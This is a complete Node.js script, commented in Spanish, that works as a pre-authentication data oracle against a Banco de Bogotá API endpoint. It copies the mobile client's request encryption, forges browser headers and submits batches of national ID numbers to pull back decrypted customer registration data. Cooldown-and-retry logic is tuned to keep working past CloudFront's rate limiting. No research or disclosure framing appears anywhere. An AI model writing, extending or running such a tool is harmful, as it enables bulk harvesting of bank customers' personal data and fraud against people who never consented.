'use strict';
// Oráculo pre-auth: register-unchecked/get-register-basic-data
// Implementa el mismo sobre AES-256-CBC + RSA-OAEP que usa el cliente móvil.
const https = require('https');
const crypto = require('crypto');
const forge = require('node-forge');

const HOST = 'mb-api-bogota.avaldigitallabs.com';
const BASE = '/api-gateway/';
const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/158.0.0.0 Safari/537.36 Edg/158.0.0.0';
const MAX_DOCS = 100;
// Rate limit medido: CloudFront permite 19 peticiones por ventana deslizante de ~60 s
// y la #20 devuelve 403. 3000 ms = 20/min, justo en el borde verificado (25/25 OK).
// El enfriamiento espera 65 s (margen sobre los ~60 s medidos) antes de reanudar.
const MIN_DELAY = 3000;
const COOLDOWN_MS = 65000;
const MAX_COOLDOWNS = 5;

function request(method, path, body, headers = {}) {
  return new Promise((resolve, reject) => {
    const data = body === undefined ? null : Buffer.from(JSON.stringify(body));
    const h = { ...headers };
    if (data) {
      h['Content-Type'] = 'application/json';
      h['Content-Length'] = data.length;
    }
    const r = https.request({ host: HOST, path, method, headers: h, timeout: 45000 }, (res) => {
      const chunks = [];
      res.on('data', (c) => chunks.push(c));
      res.on('end', () => resolve({
        status: res.statusCode,
        headers: res.headers,
        body: Buffer.concat(chunks).toString('utf8'),
      }));
    });
    r.on('timeout', () => { r.destroy(new Error('timeout')); });
    r.on('error', reject);
    if (data) r.write(data);
    r.end();
  });
}

async function getCfg() {
  const r = await request('POST', BASE + 'setup/start', {}, {
    channel: 'MB',
    'X-Version': '2',
    'User-Agent': UA,
  });
  if (r.status === 403) throw new Error('CloudFront bloqueó temporalmente (HTTP 403). Espere 2-3 minutos antes de reintentar.');
  if (r.status !== 200) throw new Error('setup/start HTTP ' + r.status);
  const publicKey = String(r.body || '').trim();
  if (!publicKey || publicKey.length < 100) throw new Error('setup/start sin clave pública');
  const lm = parseInt(r.headers['last-modified'], 10);
  const diffTime = Number.isFinite(lm) ? lm - Date.now() : 0;
  return { publicKey, diffTime };
}

function pem(publicKey) {
  const b64 = String(publicKey).replace(/-----[^-]+-----/g, '').replace(/\s+/g, '');
  return '-----BEGIN PUBLIC KEY-----\n' + b64.match(/.{1,64}/g).join('\n') + '\n-----END PUBLIC KEY-----';
}

function envelope(payload, cfg) {
  const key = crypto.randomBytes(32);
  const iv = crypto.randomBytes(16);
  const cipher = crypto.createCipheriv('aes-256-cbc', key, iv);
  const body = Buffer.concat([cipher.update(Buffer.from(JSON.stringify(payload))), cipher.final()]).toString('base64');
  const meta = {
    aesKey: key.toString('base64'),
    hash: crypto.createHash('md5').update(body).digest('hex'),
    aesInitialVector: iv.toString('base64'),
    timestamp: Date.now() + (cfg.diffTime || 0),
    cypherVersion: 4,
  };
  // node-forge replica exactamente el esquema del cliente móvil (RSA-OAEP/SHA-1).
  const statRef = Buffer.from(
    forge.pki.publicKeyFromPem(pem(cfg.publicKey)).encrypt(JSON.stringify(meta)),
    'binary'
  ).toString('base64');
  return { body, key, iv, statRef };
}

function decryptResponse(text, key, iv) {
  const raw = String(text == null ? '' : text).trim();
  if (!raw) return { json: null, plain: '', note: 'respuesta vacía' };
  let cipherText = raw;
  try {
    const outer = JSON.parse(raw);
    if (outer && typeof outer.data === 'string') cipherText = outer.data;
    else if (outer && typeof outer === 'object') return { json: outer, plain: JSON.stringify(outer, null, 2), note: 'json plano' };
  } catch (_) {}
  try {
    const d = crypto.createDecipheriv('aes-256-cbc', key, iv);
    const plain = Buffer.concat([d.update(Buffer.from(cipherText, 'base64')), d.final()]).toString('utf8');
    let json = null;
    try { json = JSON.parse(plain); } catch (_) {}
    return { json, plain, note: json ? null : 'texto descifrado no-JSON' };
  } catch (err) {
    return { json: null, plain: raw, note: 'no descifrable: ' + err.message };
  }
}

// Envía el cuerpo cifrado como string base64.
function requestRaw(path, body, headers) {
  return new Promise((resolve, reject) => {
    const data = Buffer.from(body, 'utf8');
    const h = { ...headers, 'Content-Length': data.length };
    const r = https.request({ host: HOST, path, method: 'POST', headers: h, timeout: 45000 }, (res) => {
      const chunks = [];
      res.on('data', (c) => chunks.push(c));
      res.on('end', () => resolve({ status: res.statusCode, headers: res.headers, body: Buffer.concat(chunks).toString('utf8') }));
    });
    r.on('timeout', () => r.destroy(new Error('timeout')));
    r.on('error', reject);
    r.write(data);
    r.end();
  });
}

async function queryOneRaw(doc, type, cfg) {
  const t0 = Date.now();
  const payload = {
    customer: {
      identificationType: type || 'CC',
      identificationNumber: String(doc),
      remoteAddress: '',
      channel: 'MB',
      terminalId: '',
    },
    stamper: cfg.publicKey,
  };
  const e = envelope(payload, cfg);
  try {
    const r = await requestRaw(BASE + 'register-unchecked/get-register-basic-data', e.body, {
      'Content-Type': 'application/json',
      channel: 'MB',
      'X-Version': '2',
      stat_ref: e.statRef,
      Origin: 'https://virtual.bancodebogota.co',
      Referer: 'https://virtual.bancodebogota.co/',
      'User-Agent': UA,
      Accept: 'application/json, text/plain, */*',
    });
    const dec = decryptResponse(r.body, e.key, e.iv);
    return {
      doc: String(doc),
      type: type || 'CC',
      status: r.status,
      ms: Date.now() - t0,
      headers: r.headers,
      response: dec.json,
      plain: dec.plain,
      decryptNote: dec.note,
      raw: dec.json ? undefined : r.body,
      request: {
        route: 'register-unchecked/get-register-basic-data',
        host: HOST,
        auth: 'none',
        body: payload,
      },
    };
  } catch (err) {
    return { doc: String(doc), type: type || 'CC', status: 0, ms: Date.now() - t0, error: err.message };
  }
}

function normalizeDocs(input) {
  const arr = Array.isArray(input) ? input : String(input || '').split(/[\s,;]+/);
  const out = [];
  const seen = new Set();
  for (const raw of arr) {
    const d = String(raw == null ? '' : raw).replace(/[^\dA-Za-z]/g, '').trim();
    if (!d) continue;
    if (seen.has(d)) continue;
    seen.add(d);
    out.push(d);
  }
  return out;
}

function countResults(results) {
  const counts = { total: results.length, ok: 0, conflicto: 0, error: 0 };
  for (const r of results) {
    if (r.status === 200) counts.ok++;
    else if (r.status === 409) counts.conflicto++;
    else counts.error++;
  }
  return counts;
}

async function queryMany(input, opts = {}, onProgress) {
  const docs = normalizeDocs(input);
  if (!docs.length) return { ok: false, error: 'No hay documentos para consultar.' };
  if (docs.length > MAX_DOCS) return { ok: false, error: 'Máximo ' + MAX_DOCS + ' documentos por lote (recibidos ' + docs.length + ').' };
  const type = String(opts.type || 'CC').toUpperCase();
  const rawDelay = Number(opts.delay);
  // El rate limit es técnico: nunca por debajo de MIN_DELAY o nos autobloqueamos.
  const delay = Number.isFinite(rawDelay) ? Math.max(MIN_DELAY, rawDelay) : MIN_DELAY;
  const cooldownMs = Number.isFinite(Number(opts.cooldownMs)) ? Math.max(COOLDOWN_MS, Number(opts.cooldownMs)) : COOLDOWN_MS;
  const emit = (data) => { if (typeof onProgress === 'function') { try { onProgress(data); } catch (_) {} } };
  let cfg;
  try { cfg = await getCfg(); } catch (err) { return { ok: false, error: 'No se pudo obtener la clave pública: ' + err.message }; }
  const results = [];
  let cooldowns = 0;
  let blockedFinal = false;
  for (let i = 0; i < docs.length; i++) {
    const r = await queryOneRaw(docs[i], type, cfg);
    // 403 = límite de CloudFront. No es fallo del documento: se espera el
    // enfriamiento y se REINTENTA la misma fila, sin perder el lote.
    if (r.status === 403 && cooldowns < MAX_COOLDOWNS) {
      cooldowns++;
      emit({ phase: 'cooldown', index: i + 1, total: docs.length, ms: cooldownMs, cooldown: cooldowns });
      await new Promise((res) => setTimeout(res, cooldownMs));
      try { cfg = await getCfg(); } catch (_) {}
      i--; // reintentar la misma fila
      continue;
    }
    if (r.status === 403) { blockedFinal = true; break; }
    results.push(r);
    emit({ phase: 'result', index: i + 1, total: docs.length, result: r });
    if (i < docs.length - 1 && delay) await new Promise((res) => setTimeout(res, delay));
  }
  const counts = countResults(results);
  if (blockedFinal) {
    return {
      ok: false,
      blocked: true,
      blockedAt: results.length + 1,
      cooldowns,
      error: 'CloudFront siguió bloqueando tras ' + cooldowns + ' enfriamientos de ' + Math.round(cooldownMs / 1000) + ' s. Se detuvo el lote. Reanude en unos minutos desde la fila ' + (results.length + 2) + '.',
      host: HOST,
      route: 'register-unchecked/get-register-basic-data',
      type,
      delay,
      counts,
      results,
    };
  }
  return { ok: true, host: HOST, route: 'register-unchecked/get-register-basic-data', type, delay, cooldowns, counts, results };
}

async function queryOne(doc, type, cfg) {
  const c = cfg || await getCfg();
  return queryOneRaw(doc, type, c);
}

module.exports = { queryMany, queryOne, getCfg, normalizeDocs, MAX_DOCS, MIN_DELAY, COOLDOWN_MS };
